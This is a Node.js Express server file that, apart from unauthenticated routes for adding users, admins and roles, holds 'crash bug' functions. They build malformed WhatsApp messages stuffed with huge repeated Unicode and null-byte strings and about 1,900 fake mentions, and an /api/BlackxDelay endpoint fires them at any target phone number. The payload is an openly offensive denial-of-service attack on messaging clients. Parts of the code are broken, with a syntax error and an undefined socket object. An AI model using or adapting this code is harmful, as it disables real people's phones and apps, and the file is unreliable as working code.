const express = require("express");
const fs = require("fs");
const crypto = require("crypto");
const app = express();
const PORT = process.env.PORT || 3000;

app.use(express.json());
app.use(express.static("public"));

const loadUsers = () => JSON.parse(fs.readFileSync("./users.json", "utf8"));
const saveUsers = (data) => fs.writeFileSync("./users.json", JSON.stringify(data, null, 2));

app.post("/api/add-user", (req, res) => {
  const { phone, role } = req.body;
  const users = loadUsers();
  users.push({ phone, role });
  saveUsers(users);
  res.json({ success: true, message: "User added." });
});

app.post("/api/add-admin", (req, res) => {
  const { phone } = req.body;
  const users = loadUsers();
  users.push({ phone, role: "admin" });
  saveUsers(users);
  res.json({ success: true, message: "Admin added." });
});

app.post("/api/change-role", (req, res) => {
  const { phone, newRole } = req.body;
  const users = loadUsers();
  const user = users.find(u => u.phone === phone);
  if (user) {
    user.role = newRole;
    saveUsers(users);
    res.json({ success: true, message: "Role updated." });
  } else {
    res.status(404).json({ success: false, message: "User not found." });
  }
});

//funcbug
async function Babi(target) {
  const msg = {
    newsletterAdminInviteMessage: {
      newsletterJid: "123458483@newsletter",
      newsletterName: "𝐑𝐚𝐳𝐨𝐫  𝐂𝐫𝐚𝐬𝐡 𝐣𝐬𝐨𝐧" + "ោ៝".repeat(10000),
      caption: "𝐑𝐚𝐳𝐨𝐫  𝐂𝐫𝐚𝐬𝐡 𝐣𝐬𝐨𝐧" + "ោ៝".repeat(10000),
      inviteExpiration: Date.now(),
      contextInfo: {
        participant: target,
        mentionedJid: [
          "0@s.whatsapp.net",
          ...Array.from(
            { length: 1900 },
            () => 
            "1" + Math.floor(Math.random
              () * 50000) + "@s.whatsapp.net"
         ),
        ],
      },
    },
  };
  
  await Dummysock.relayMessage(target, msg, {
    messageId: "",
    participant: { jid: target },
    userJid: target,
    
  });
}

async function protocol(target) {
  let smg = {
    viewOnceMessage: {
      message: {
        interactiveMessage: {
          contextInfo: {
            participant: target,
            mentionedJid: [
              "0@s.whatsapp.net",
              ...Array. from(
              { length: 1900 },
              () =>
              "1" + Math.floor(Math.random() * 5000000) + "@s.whatsapp.net"
                         ),
                        ],
                       },
                       body: { text: "Razor Crash" },
                       footer: { text: "\u0000".repeat(25000) },
                      nativeFlowMessage: {
                        messageParamsjson:
                    "\u0000".repeat(10000),
          },
        },
      },
    },
  };
  
  await Dummysock.relayMessage(target, smg, {
    messageId: "",
    participant: { jid: target },
  });
}

app.post("/api/BlackxDelay", async (req, res) => {
  const { target } = req.body;
  if (!target) {
    return res.status(400).json({ success: false, message: "Target number is required." });
  }

  try {
    await Babi(target, {});
    await Babi(target, {});
    await protocol(target, {});
    await protocol(target, {));
    res.json({ success: true, message: `Bug terkirim ke ${target}` });
  } catch (err) {
    res.status(500).json({ success: false, message: "Gagal kirim bug", error: err.message });
  }
});

app.listen(PORT, () => console.log(`Server running on port ${PORT}`));